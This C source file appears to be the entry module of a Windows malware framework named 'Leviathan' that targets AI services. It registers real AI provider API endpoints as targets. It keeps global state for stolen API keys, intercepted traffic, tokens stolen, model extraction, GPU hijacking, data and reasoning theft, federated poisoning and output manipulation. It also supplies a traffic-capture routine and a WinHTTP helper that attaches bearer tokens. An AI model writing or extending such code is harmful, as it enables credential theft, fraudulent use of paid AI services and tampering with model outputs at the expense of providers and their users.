/*
 * parasite_main — AI parasite engine entry point.
 * Initializes the target registry, core globals, and HTTP helper.
 * Other modules in ai_parasite/ call into the helpers exposed here.
 */

#include "../include/leviathan.h"
#include "../include/ai_parasite.h"

/* ════════════════ GLOBALS ════════════════ */
AIParasite       g_ai_parasites[APE_MAX_SERVICES];
u32              g_ai_parasite_count = 0;
ModelExtraction  g_extraction_targets[APE_MAX_EXTRACTIONS];
u32              g_extraction_count = 0;
GPUParasite      g_gpu_parasite = { 0 };
DataTheft        g_data_theft[APE_MAX_DATATHEFT];
u32              g_data_theft_count = 0;
ReasoningTheft   g_reasoning_thefts[APE_MAX_REASONING];
u32              g_reasoning_count = 0;
FedPoisonState   g_fed_poison = { 0 };
OutputManipState g_output_manip = { 0 };

/* ════════════════ REGISTRY ════════════════ */
static void ape_register_service(const char *name,
                                 const char *endpoint,
                                 const char *path,
                                 const char *model) {
    if (g_ai_parasite_count >= APE_MAX_SERVICES - 1) return;
    AIParasite *p = &g_ai_parasites[g_ai_parasite_count++];
    p->service_name       = ape_strdup(name);
    p->api_endpoint        = ape_strdup(endpoint);
    p->api_path            = ape_strdup(path);
    p->default_model       = ape_strdup(model);
    p->stolen_api_keys     = NULL;
    p->keys_count          = 0;
    p->keys_capacity       = 0;
    p->total_tokens_stolen = 0;
    p->cost_saved          = 0.0f;
    p->intercepted_traffic = NULL;
    p->traffic_size        = 0;
    p->traffic_capacity    = 0;
}

void ape_init_registry(void) {
    static int done = 0;
    if (done) return;
    done = 1;

    memset(g_ai_parasites,       0, sizeof(g_ai_parasites));
    memset(g_extraction_targets, 0, sizeof(g_extraction_targets));
    memset(&g_gpu_parasite,      0, sizeof(g_gpu_parasite));
    memset(g_data_theft,         0, sizeof(g_data_theft));
    memset(g_reasoning_thefts,   0, sizeof(g_reasoning_thefts));
    memset(&g_fed_poison,        0, sizeof(g_fed_poison));
    memset(&g_output_manip,      0, sizeof(g_output_manip));

    g_ai_parasite_count  = 0;
    g_extraction_count   = 0;
    g_data_theft_count   = 0;
    g_reasoning_count    = 0;

    ape_register_service("OpenAI",   "api.openai.com",
                         "/v1/chat/completions", "gpt-4");
    ape_register_service("Claude",   "api.anthropic.com",
                         "/v1/messages",         "claude-3-opus-20240229");
    ape_register_service("Gemini",   "generativelanguage.googleapis.com",
                         "/v1beta/models/gemini-ultra:generateContent",
                         "gemini-ultra");
    ape_register_service("Copilot",   "api.github.com/copilot",
                         "/copilot completions",  "copilot-chat");
    ape_register_service("DeepSeek", "api.deepseek.com",
                         "/v1/chat/completions", "deepseek-chat");
    ape_register_service("Grok",     "api.x.ai",
                         "/v1/chat/completions", "grok-1.5");
    ape_register_service("Mistral",  "api.mistral.ai",
                         "/v1/chat/completions", "mistral-large-latest");

    /* reserve a NULL terminator slot for walking loops */
    g_ai_parasites[g_ai_parasite_count].service_name = NULL;
    g_ai_parasites[g_ai_parasite_count].api_endpoint = NULL;
}

/* ════════════════ SMALL HELPERS ════════════════ */
char *ape_strdup(const char *s) {
    if (!s) return NULL;
    size_t n = strlen(s) + 1;
    char *o = (char *)HeapAlloc(GetProcessHeap(), 0, n);
    if (o) {
        memcpy(o, s, n);
        o[n - 1] = 0;
    }
    return o;
}

void *ape_memmem(const void *hay, size_t hay_len,
                 const void *needle, size_t needle_len) {
    if (needle_len == 0 || hay_len < needle_len) return NULL;
    const u8 *h  = (const u8 *)hay;
    const u8 *n  = (const u8 *)needle;
    size_t last  = hay_len - needle_len;
    for (size_t i = 0; i <= last; i++) {
        if (h[i] == n[0] && memcmp(h + i, n, needle_len) == 0)
            return (void *)(h + i);
    }
    return NULL;
}

char *ape_strcasestr(const char *hay, const char *needle) {
    if (!hay || !needle) return NULL;
    size_t nl = strlen(needle);
    if (nl == 0) return (char *)hay;
    for (const char *p = hay; *p; p++) {
        if (_strnicmp(p, needle, nl) == 0) return (char *)p;
    }
    return NULL;
}

void ape_capture_traffic(AIParasite *p, const u8 *data, u32 len) {
    if (!p || !data || !len) return;
    u32 need = p->traffic_size + len + 2;
    if (need > p->traffic_capacity) {
        u32 newcap = p->traffic_capacity ? p->traffic_capacity * 2 : APE_BUF_CHUNK;
        while (newcap < need) newcap *= 2;
        u8 *r = (u8 *)HeapReAlloc(GetProcessHeap(), 0,
                                  p->intercepted_traffic, newcap);
        if (!r) return;
        p->intercepted_traffic  = r;
        p->traffic_capacity     = newcap;
    }
    memcpy(p->intercepted_traffic + p->traffic_size, data, len);
    p->traffic_size += len;
    p->intercepted_traffic[p->traffic_size++] = '\n';
}

int ape_service_for_prefix(const char *key_prefix) {
    for (u32 i = 0; i < g_ai_parasite_count; i++) {
        /* crude mapping by known suffix scheme handled in harvest module */
        if (g_ai_parasites[i].service_name &&
            _stricmp(g_ai_parasites[i].service_name, key_prefix) == 0)
            return (int)i;
    }
    return -1;
}

int ape_keys_equal(const char *a, const char *b) {
    return lv_constant_time_compare((const u8 *)a, (const u8 *)b,
                                    (u32)strlen(a) + 1);
}

/* ════════════════ WINHTTP HELPER ════════════════ */
int ape_http_perform(const ApeHTTPRequest *req) {
    if (!req || !req->resp_buf || req->resp_buf_cap == 0) return 0;

    HINTERNET hSession = WinHttpOpen(L"Leviathan/Omega", 0, 0, 0, 0);
    if (!hSession) return 0;

    HINTERNET hConnect = WinHttpConnect(hSession, req->host, req->port, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        return 0;
    }

    DWORD flags = (req->secure ? WINHTTP_FLAG_SECURE : 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, req->method, req->path,
                                            NULL, NULL, NULL, flags);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return 0;
    }

    /* Authorization header (Bearer) */
    wchar_t auth_hdr[512] = { 0 };
    if (req->bearer_token && req->bearer_token[0]) {
        swprintf(auth_hdr, 512, L"Authorization: Bearer %S", req->bearer_token);
        WinHttpAddRequestHeaders(hRequest, auth_hdr, (DWORD)-1,
                                 WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);
    }

    /* extra headers (pre-formatted, CRLF separated) */
    if (req->extra_headers && req->extra_headers[0]) {
        size_t len = strlen(req->extra_headers) + 1;
        wchar_t *wh = (wchar_t *)HeapAlloc(GetProcessHeap(), 0, len * 2);
        if (wh) {
            MultiByteToWideChar(CP_ACP, 0, req->extra_headers, (int)len,
                                 wh, (int)len);
            WinHttpAddRequestHeaders(hRequest, wh, (DWORD)-1,
                                     WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);
            HeapFree(GetProcessHeap(), 0, wh);
        }
    }

    BOOL ok = WinHttpSendRequest(hRequest,
                                 WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                 (LPVOID)req->body, req->body_len,
                                 req->body_len, 0);
    if (!ok) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return 0;
    }

    if (!WinHttpReceiveResponse(hRequest, NULL)) {
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        return 0;
    }

    u32 total = 0;
    DWORD got = 0;
    u8  chunk[8192];
    while (total + 1 < req->resp_buf_cap &&
           WinHttpReadData(hRequest, chunk, sizeof(chunk), &got) && got > 0) {
        u32 copy = APE_MIN((u32)got, req->resp_buf_cap - 1 - total);
        memcpy(req->resp_buf + total, chunk, copy);
        total += copy;
        if (copy != got) break;
        if (got < sizeof(chunk)) break;
    }
    req->resp_buf[total] = 0;
    ((ApeHTTPRequest *)req)->resp_len = total;

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return 1;
}

/* ════════════════ ENTRY POINT ════════════════ */
void parasite_main(void) {
    ape_init_registry();
    /* Spawn the unified chain (lib side will call all_ai_parasite_chain). */
    all_ai_parasite_chain();
}
